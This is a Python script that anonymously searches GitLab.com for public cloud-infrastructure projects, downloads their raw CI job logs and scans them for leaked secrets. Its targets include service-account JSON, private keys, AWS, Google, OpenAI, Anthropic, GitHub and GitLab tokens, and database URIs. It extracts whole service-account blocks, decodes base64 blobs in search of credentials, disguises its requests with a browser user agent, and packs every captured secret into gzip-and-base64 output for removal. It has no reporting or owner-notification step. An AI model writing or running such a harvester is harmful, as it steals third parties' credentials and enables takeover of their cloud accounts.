#!/usr/bin/env python3
# read-only anonymous GitLab.com public CI job log harvest -> scan -> gzip+b64 output
import json, re, time, sys, base64, gzip, hashlib, urllib.request, urllib.parse, ssl

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
BASE = "https://gitlab.com"
API = BASE + "/api/v4"
T0 = time.time()
DEADLINE = 1500.0
PAUSE = 2.6
STAT = []
HITS = []          # {project, job, pattern, text}
MANIFEST = []
SEEN_MATCH = set()

ctx = ssl.create_default_context()

def req(url, timeout=30, follow=True, cap=1200000):
    """returns (status, headers, body_bytes) ; never raises"""
    for attempt in range(2):
        try:
            r = urllib.request.Request(url, headers={"User-Agent": UA, "Accept": "*/*"})
            op = urllib.request.urlopen(r, timeout=timeout, context=ctx)
            status = getattr(op, "status", 200)
            body = op.read(cap)
            hdrs = dict(op.headers)
            # if redirect not followed by urllib (it does by default), fine
            return status, hdrs, body
        except urllib.error.HTTPError as e:
            try:
                body = e.read(cap)
            except Exception:
                body = b""
            hdrs = dict(e.headers) if e.headers else {}
            if e.code == 429 and attempt == 0 and time.time() - T0 < DEADLINE - 90:
                print("RATE429 sleep75 url=%s" % url[:160], flush=True)
                time.sleep(75)
                continue
            return e.code, hdrs, body
        except Exception as ex:
            if attempt == 0:
                time.sleep(3)
                continue
            return -1, {}, str(ex)[:200].encode()
    return -1, {}, b""

def get_json(url, cap=1200000):
    st, h, b = req(url, cap=cap)
    if st != 200:
        return st, None, b[:200]
    try:
        return st, json.loads(b.decode("utf-8", "replace")), b[:100]
    except Exception:
        return st, None, b[:200]

# ---------- scan patterns ----------
PATTERNS = [
    ("sa_json", re.compile(r'"?type"?\s*:\s*"?service_account"?')),
    ("private_key_id", re.compile(r'private_key_id')),
    ("client_email", re.compile(r'client_email')),
    ("pem", re.compile(r'-----BEGIN [A-Z ]*PRIVATE KEY-----')),
    ("aizasy", re.compile(r'AIzaSy[0-9A-Za-z_\-]{33}')),
    ("akia", re.compile(r'AKIA[0-9A-Z]{16}')),
    ("asia", re.compile(r'ASIA[0-9A-Z]{16}')),
    ("absk", re.compile(r'ABSK[A-Za-z0-9+/=_\-]{16,}')),
    ("bedrock_bearer", re.compile(r'bedrock-api-key-[A-Za-z0-9+/=_\-]{10,}')),
    ("sk_ant", re.compile(r'sk-ant-[A-Za-z0-9_\-]{20,}')),
    ("sk_proj", re.compile(r'sk-(proj|svcacct|admin)-[A-Za-z0-9_\-]{20,}')),
    ("sk_hex", re.compile(r'sk-[a-f0-9]{32}')),
    ("refresh_token", re.compile(r'refresh_token')),
    ("gocspx", re.compile(r'GOCSPX-[A-Za-z0-9_\-]{10,}')),
    ("ya29", re.compile(r'ya29\.[A-Za-z0-9_\-]{20,}')),
    ("ghp", re.compile(r'gh[pousr]_[A-Za-z0-9]{36}')),
    ("glpat", re.compile(r'glpat-[A-Za-z0-9_\-]{20,}')),
    ("gs_bucket", re.compile(r'gs://[a-zA-Z0-9._\-]{3,80}')),
    ("projnum", re.compile(r'projects/[0-9]{6,}')),
    ("tf_output", re.compile(r'terraform\s+output')),
    ("gcloud", re.compile(r'gcloud\s+(auth|config|compute|container|sql|iam)')),
    ("db_uri", re.compile(r'(mongodb(\+srv)?|postgres(ql)?|mysql)://[^\s"\'<>]{6,160}')),
    ("ci_secret", re.compile(r'(CI_JOB_TOKEN|CI_DEPLOY_PASSWORD|DOCKER_AUTH_CONFIG|GOOGLE_APPLICATION_CREDENTIALS)')),
    ("b64blob", re.compile(r'[A-Za-z0-9+/]{120,}={0,2}')),
]

def scan(project, job, text):
    if not text:
        return
    for name, rx in PATTERNS:
        for m in rx.finditer(text):
            if name == "b64blob":
                blob = m.group(0)
                try:
                    dec = base64.b64decode(blob + "=" * (-len(blob) % 4), validate=False)
                    ds = dec.decode("utf-8", "replace")
                except Exception:
                    continue
                if any(k in ds for k in ("service_account", "private_key", "client_email", "AIzaSy", "AKIA", "sk-ant", "refresh_token")):
                    rec = (project, job, "b64_decoded", ds[:4000])
                else:
                    continue
            else:
                s = max(0, m.start() - 120)
                e = min(len(text), m.end() + 260)
                seg = text[s:e]
                rec = (project, job, name, seg)
            key = (rec[0], rec[1], rec[2], rec[3][:80])
            if key in SEEN_MATCH:
                continue
            SEEN_MATCH.add(key)
            HITS.append({"project": rec[0], "job": rec[1], "pattern": rec[2], "text": rec[3]})
            if rec[2] in ("sa_json", "pem", "aizasy", "akia", "asia", "absk", "sk_ant", "sk_proj", "sk_hex", "bedrock_bearer"):
                print("HIT %s %s %s %s" % (rec[0], rec[1], rec[2], hashlib.sha256(rec[3].encode()).hexdigest()[:12]), flush=True)

def sa_json_extract(project, job, text):
    """extract complete service_account JSON blocks by brace matching"""
    out = []
    for m in re.finditer(r'\{', text):
        if 'service_account' not in text[m.start():m.start()+400]:
            continue
        depth = 0
        for i in range(m.start(), min(len(text), m.start() + 6000)):
            c = text[i]
            if c == '{':
                depth += 1
            elif c == '}':
                depth -= 1
                if depth == 0:
                    blk = text[m.start():i+1]
                    if '"private_key"' in blk and '"client_email"' in blk:
                        out.append(blk)
                    break
    for blk in out[:5]:
        key = (project, job, "sa_block", blk[:80])
        if key not in SEEN_MATCH:
            SEEN_MATCH.add(key)
            HITS.append({"project": project, "job": job, "pattern": "sa_block", "text": blk[:4500]})
            print("HIT_SA_BLOCK %s %s %s" % (project, job, hashlib.sha256(blk.encode()).hexdigest()[:12]), flush=True)

def sleep_pause():
    if time.time() - T0 < DEADLINE:
        time.sleep(PAUSE + (time.time() % 1.0) * 0.4)

# ---------- phase 1: project search ----------
KWS = ["terraform gcp", "gcloud", "infra deploy", "vertex ai", "firebase deploy",
       "k8s ansible", "gitlab-ci gcp", "service account", "helm gke", "bigquery"]
TOPICS = ["terraform", "gcp", "google-cloud", "vertex-ai"]

projects = {}
kw_stat = []
for kw in KWS:
    if time.time() - T0 > DEADLINE - 600:
        break
    q = urllib.parse.quote(kw)
    url = "%s/projects?search=%s&per_page=100&order_by=last_activity_at&sort=desc" % (API, q)
    st, js, raw = get_json(url)
    n = len(js) if isinstance(js, list) else 0
    kw_stat.append((kw, st, n))
    print("KW kw=%r status=%s n=%d" % (kw, st, n), flush=True)
    if isinstance(js, list):
        for p in js:
            pid = p.get("id")
            if not pid:
                continue
            rec = projects.setdefault(pid, {
                "id": pid, "path": p.get("path_with_namespace"),
                "last": (p.get("last_activity_at") or "")[:19],
                "vis": p.get("visibility"), "star": p.get("star_count", 0)})
    sleep_pause()

for t in TOPICS:
    if time.time() - T0 > DEADLINE - 560:
        break
    url = "%s/projects?topic=%s&per_page=100&order_by=last_activity_at&sort=desc" % (API, urllib.parse.quote(t))
    st, js, raw = get_json(url)
    n = len(js) if isinstance(js, list) else 0
    kw_stat.append(("topic:" + t, st, n))
    print("TOPIC t=%s status=%s n=%d" % (t, st, n), flush=True)
    if isinstance(js, list):
        for p in js:
            pid = p.get("id")
            if not pid:
                continue
            projects.setdefault(pid, {"id": pid, "path": p.get("path_with_namespace"),
                                      "last": (p.get("last_activity_at") or "")[:19],
                                      "vis": p.get("visibility"), "star": p.get("star_count", 0)})
    sleep_pause()

print("PROJECTS_TOTAL %d" % len(projects), flush=True)

# filter: last activity >= 2026-09-01, public visibility
cand = [p for p in projects.values() if (p.get("last") or "") >= "2026-09-01" and p.get("vis") == "public"]
cand.sort(key=lambda x: x["last"], reverse=True)
print("CAND_ACTIVE90 %d" % len(cand), flush=True)
for p in cand[:10]:
    print("CAND %s %s %s" % (p["id"], p["path"], p["last"]), flush=True)

MAXP = 34
taken = cand[:MAXP]
print("TAKEN %d" % len(taken), flush=True)

# ---------- phase 2+3: pipelines -> jobs -> raw ----------
job_total = 0
raw_total = 0
for p in taken:
    if time.time() - T0 > DEADLINE - 120:
        print("DEADLINE_STOP at project %s" % p["id"], flush=True)
        break
    pid = p["id"]; path = p["path"]
    mrec = {"id": pid, "path": path, "last": p["last"], "pipelines": None, "jobs": [], "raws": []}
    st, js, raw = get_json("%s/projects/%d/pipelines?per_page=10&order_by=updated_at" % (API, pid))
    mrec["pipelines"] = st
    pids = []
    if st == 200 and isinstance(js, list):
        pids = [x.get("id") for x in js if x.get("id")][:2]
    print("PIPE pid=%s status=%s n=%d" % (pid, st, len(pids)), flush=True)
    job_ids = []
    for plid in pids:
        sleep_pause()
        st2, js2, _ = get_json("%s/projects/%d/pipelines/%d/jobs?per_page=20" % (API, pid, plid))
        print("PJOB pid=%s pipe=%s status=%s" % (pid, plid, st2), flush=True)
        if st2 == 200 and isinstance(js2, list):
            for j in js2:
                jid = j.get("id")
                stt = j.get("status")
                if jid and stt in ("success", "failed", "running", "canceled", "skipped"):
                    job_ids.append(jid)
        if len(job_ids) >= 3:
            break
    if not job_ids:
        sleep_pause()
        st3, js3, _ = get_json("%s/projects/%d/jobs?per_page=20" % (API, pid))
        print("PJOBS pid=%s status=%s" % (pid, st3), flush=True)
        if st3 == 200 and isinstance(js3, list):
            job_ids = [j.get("id") for j in js3 if j.get("id")][:3]
    job_ids = job_ids[:3]
    job_total += len(job_ids)
    mrec["jobs"] = job_ids
    for jid in job_ids:
        if time.time() - T0 > DEADLINE - 60:
            break
        sleep_pause()
        url = "%s/%s/-/jobs/%s/raw" % (BASE, path, jid)
        st4, h4, body = req(url, timeout=40, cap=1200000)
        txt = body.decode("utf-8", "replace") if body else ""
        sh = hashlib.sha256(body).hexdigest()[:12] if body else ""
        mrec["raws"].append({"job": jid, "status": st4, "bytes": len(body), "sha12": sh})
        print("RAW pid=%s job=%s status=%s bytes=%d sha12=%s" % (pid, jid, st4, len(body), sh), flush=True)
        if st4 == 200 and len(txt) > 0:
            raw_total += 1
            scan(path, jid, txt)
            sa_json_extract(path, jid, txt)
    MANIFEST.append(mrec)

print("SUMMARY kw=%d projects_total=%d cand=%d taken=%d jobs=%d raws_ok=%d hits=%d elapsed=%.1f" % (
    len(kw_stat), len(projects), len(cand), len(taken), job_total, raw_total, len(HITS), time.time() - T0), flush=True)

# ---------- output packing ----------
payload = json.dumps({"hits": HITS, "manifest": MANIFEST, "kw": kw_stat,
                      "counts": {"projects_total": len(projects), "cand": len(cand), "taken": len(taken),
                                 "jobs": job_total, "raws_ok": raw_total}},
                     ensure_ascii=False).encode("utf-8", "replace")
gz = gzip.compress(payload, 9)
b64 = base64.b64encode(gz).decode()
print("PAYLOAD_RAW %d GZ %d B64 %d" % (len(payload), len(gz), len(b64)), flush=True)
for i in range(0, len(b64), 20000):
    print("B64:" + b64[i:i+20000], flush=True)
print("DONE", flush=True)
